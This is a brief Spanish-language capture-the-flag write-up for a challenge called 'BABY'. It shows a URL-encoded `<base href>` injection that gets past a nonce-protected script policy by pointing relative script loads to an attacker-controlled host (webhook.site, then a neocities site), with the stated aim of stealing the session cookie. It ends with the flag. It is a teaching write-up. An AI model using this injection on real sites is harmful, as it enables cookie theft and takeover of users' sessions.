# BABY

Lo primero que intenté fue hacer XSS y redigir la cookie de sesión a una instancia de https://webhook.site:

<img width="749" height="66" alt="2026-11-22-194347_749x66_scrot" src="https://github.com/user-attachments/assets/bc3abe6d-3367-46ba-89fc-6d4a494c7bd6" />

Está protegido por un nonce, pero probamos con esto:

```
>>> parse.quote_plus('<base href="https://webhook.site/" />')
'%3Cbase+href%3D%22https%3A%2F%2Fwebhook.site%2F%22+%2F%3E'
```

<img width="1215" height="244" alt="2026-11-22-200646_1215x244_scrot" src="https://github.com/user-attachments/assets/e764c75c-03fc-4809-93de-2897d2b691b0" />

`<base>` redefine la URL base para resolver rutas relativas en el documento. El reto usa un archivo `script.js` así que si conseguimos falsificar uno el sitio terminará cargándolo.

Para estas tareas tengo un sitio en https://neocities.org.
<img width="1356" height="147" alt="2026-11-22-202137_1356x147_scrot" src="https://github.com/user-attachments/assets/ae945778-ca0c-4436-8bd8-8ba9ed6ac6d3" />

```
>>> parse.quote_plus('<base href="https://street14.neocities.org" />')
'%3Cbase+href%3D%22https%3A%2F%2Fstreet14.neocities.org%22+%2F%3E'
```

<img width="1216" height="566" alt="2026-11-22-204220_1216x566_scrot" src="https://github.com/user-attachments/assets/d921fcfe-c9e6-43f4-800d-ab86a4e2a3a2" />

`FLAG{base_is_basic}`



